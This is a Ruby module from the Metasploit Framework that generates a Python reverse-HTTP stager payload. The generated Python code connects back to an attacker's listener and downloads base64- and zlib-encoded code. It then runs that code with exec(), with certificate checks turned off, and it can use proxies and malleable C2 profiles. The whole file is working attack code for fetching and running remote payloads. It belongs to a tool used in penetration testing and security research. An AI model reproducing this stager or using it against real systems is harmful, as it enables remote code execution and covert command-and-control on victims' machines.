# -*- coding: binary -*-

module Msf

module Payload::Python::ReverseHttp

  include Msf::Payload::UUID::Options

  def initialize(info = {})
    super(info)
    register_options([
      OptPath.new('MALLEABLEC2', [false, 'Path to a file containing the malleable C2 profile'])
    ])
    register_advanced_options(
      Msf::Opt::http_header_options +
      Msf::Opt::http_proxy_options
    )
    deregister_options('HttpProxyType')
  end

  #
  # Generate the first stage
  #
  def generate(opts={})
    ds = opts[:datastore] || datastore
    opts.merge!({
      host:           ds['LHOST'] || '127.127.127.127',
      port:           ds['LPORT'],
      proxy_host:     ds['HttpProxyHost'],
      proxy_port:     ds['HttpProxyPort'],
      proxy_user:     ds['HttpProxyUser'],
      proxy_pass:     ds['HttpProxyPass'],
      user_agent:     ds['HttpUserAgent'],
      header_host:    ds['HttpHostHeader'],
      header_cookie:  ds['HttpCookie'],
      header_referer: ds['HttpReferer'],
      ssl_version:    ds['SSLVersion']
    })
    opts[:scheme] = 'http' if opts[:scheme].nil?

    generate_reverse_http(opts)
  end

  #
  # Return the callback URL
  #
  def generate_callback_url(opts)
    # required opts:
    #   host, port, scheme
    if Rex::Socket.is_ipv6?(opts[:host])
      target_url = "#{opts[:scheme]}://[#{opts[:host]}]"
    else
      target_url = "#{opts[:scheme]}://#{opts[:host]}"
    end

    target_url << ':'
    target_url << opts[:port].to_s
    target_url << luri
    target_url << generate_callback_uri(opts)
    target_url
  end

  #
  # Return the longest URI that fits into our available space
  #
  def generate_callback_uri(opts={})
    uri_req_len = 30 + luri.length + rand(256 - (30 + luri.length))

    # Generate the short default URL if we don't have enough space
    if self.available_space.nil? || dynamic_size? || required_space > self.available_space
      uri_req_len = 30
    end

    uuid = generate_payload_uuid(arch: ARCH_PYTHON, platform: 'python')
    generate_uri_uuid_mode(opts[:uri_uuid_mode] || :init_python, uri_req_len, uuid: uuid)
  end

  def generate_reverse_http(opts={})
    # required opts:
    #  proxy_host, proxy_port, scheme, user_agent
    var_escape = lambda { |txt|
      txt.gsub('\\', '\\' * 4).gsub('\'', %q(\\\'))
    }

    proxy_host = opts[:proxy_host]
    proxy_port = opts[:proxy_port]
    proxy_user = opts[:proxy_user]
    proxy_pass = opts[:proxy_pass]

    urllib_fromlist = ['\'build_opener\'']
    urllib_fromlist << '\'HTTPSHandler\'' if opts[:scheme] == 'https'
    if proxy_host.to_s != ''
      urllib_fromlist << '\'ProxyHandler\''
      unless proxy_user.to_s == '' && proxy_pass.to_s == ''
        urllib_fromlist << '\'ProxyBasicAuthHandler\''
      end
    end
    urllib_fromlist = '[' + urllib_fromlist.join(',') + ']'

    cmd  = "import zlib,base64,sys\n"
    cmd << "vi=sys.version_info\n"
    cmd << "ul=__import__({2:'urllib2',3:'urllib.request'}[vi[0]],fromlist=#{urllib_fromlist})\n"
    cmd << "hs=[]\n"
    if opts[:scheme] == 'https'
      # Context added to HTTPSHandler in 2.7.9 and 3.4.3
      cmd << "if (vi[0]==2 and vi>=(2,7,9)) or vi>=(3,4,3):\n"
      cmd << "\timport ssl\n"
      python_version = Msf::Payload::Python::SSL_VERSIONS[opts[:ssl_version].to_s.upcase]
      legacy = %w[TLSv1 TLSv1_1].include?(python_version)
      if python_version
        cmd << "\tif hasattr(ssl,'TLSVersion'):\n"
        cmd << "\t\tsc=ssl.SSLContext(getattr(ssl,'PROTOCOL_TLS_CLIENT',getattr(ssl,'PROTOCOL_TLS',ssl.PROTOCOL_SSLv23)))\n"
        cmd << "\t\tsc.minimum_version=getattr(ssl.TLSVersion,'#{python_version}')\n"
        cmd << "\t\tsc.maximum_version=getattr(ssl.TLSVersion,'#{python_version}')\n"
        if legacy
          cmd << "\t\ttry:sc.set_ciphers('DEFAULT:@SECLEVEL=0')\n"
          cmd << "\t\texcept ssl.SSLError:\n"
          cmd << "\t\t\tsc=ssl.SSLContext(getattr(ssl,'PROTOCOL_TLS_CLIENT',getattr(ssl,'PROTOCOL_TLS',ssl.PROTOCOL_SSLv23)))\n"
          cmd << "\t\t\tsc.minimum_version=getattr(ssl.TLSVersion,'#{python_version}')\n"
          cmd << "\t\t\tsc.maximum_version=getattr(ssl.TLSVersion,'#{python_version}')\n"
        end
        cmd << "\telif hasattr(ssl,'PROTOCOL_#{python_version}'):\n"
        cmd << "\t\tsc=ssl.SSLContext(ssl.PROTOCOL_#{python_version})\n"
        if legacy
          cmd << "\t\ttry:sc.set_ciphers('DEFAULT:@SECLEVEL=0')\n"
          cmd << "\t\texcept ssl.SSLError:sc=ssl.SSLContext(ssl.PROTOCOL_#{python_version})\n"
        end
        cmd << "\telse:\n"
        cmd << "\t\ttry:sys.stderr.write(\"SSLVersion pin unavailable on this Python/OpenSSL build; using default TLS\\n\")\n"
        cmd << "\t\texcept (AttributeError,IOError,OSError,ValueError):pass\n"
        cmd << "\t\tsc=ssl.SSLContext(ssl.PROTOCOL_SSLv23)\n"
      else
        cmd << "\tsc=ssl.SSLContext(ssl.PROTOCOL_SSLv23)\n"
      end
      cmd << "\tsc.check_hostname=False\n"
      cmd << "\tsc.verify_mode=ssl.CERT_NONE\n"
      cmd << "\ths.append(ul.HTTPSHandler(0,sc))\n"
      if python_version
        cmd << "else:\n"
        cmd << "\ttry:sys.stderr.write(\"SSLVersion pin requires Python 2.7.9+ or 3.4.3+; using default TLS\\n\")\n"
        cmd << "\texcept (AttributeError,IOError,OSError,ValueError):pass\n"
      end
    end

    if proxy_host.to_s != ''
      proxy_url = "http://"
      unless proxy_user.to_s == '' && proxy_pass.to_s == ''
        proxy_url << "#{Rex::Text.uri_encode(proxy_user)}:#{Rex::Text.uri_encode(proxy_pass)}@"
      end
      proxy_url << (Rex::Socket.is_ipv6?(proxy_host) ? "[#{proxy_host}]" : proxy_host)
      proxy_url << ":#{proxy_port}"

      cmd << "hs.append(ul.ProxyHandler({'#{opts[:scheme]}':'#{var_escape.call(proxy_url)}'}))\n"
      unless proxy_user.to_s == '' && proxy_pass.to_s == ''
        cmd << "hs.append(ul.ProxyBasicAuthHandler())\n"
      end
    end

    headers = []
    headers << "('User-Agent','#{var_escape.call(opts[:user_agent])}')"
    headers << "('Cookie','#{var_escape.call(opts[:header_cookie])}')" if opts[:header_cookie]
    headers << "('Referer','#{var_escape.call(opts[:header_referer])}')" if opts[:header_referer]

    cmd << "o=ul.build_opener(*hs)\n"
    cmd << "o.addheaders=[#{headers.join(',')}]\n"
    if opts[:header_host]
      cmd << "exec(zlib.decompress(base64.b64decode(o.open(ul.Request('#{generate_callback_url(opts)}',None,{'Host':'#{var_escape.call(opts[:header_host])}'})).read())))\n"
    else
      cmd << "exec(zlib.decompress(base64.b64decode(o.open('#{generate_callback_url(opts)}').read())))\n"
    end

    py_create_exec_stub(cmd)
  end

  #
  # Determine the maximum amount of space required for the features requested
  #
  def required_space
    # Start with our cached default generated size
    space = cached_size

    # Add 100 bytes for the encoder to have some room
    space += 100

    # Make room for the maximum possible URL length
    space += 256

    # The final estimated size
    space
  end

end

end

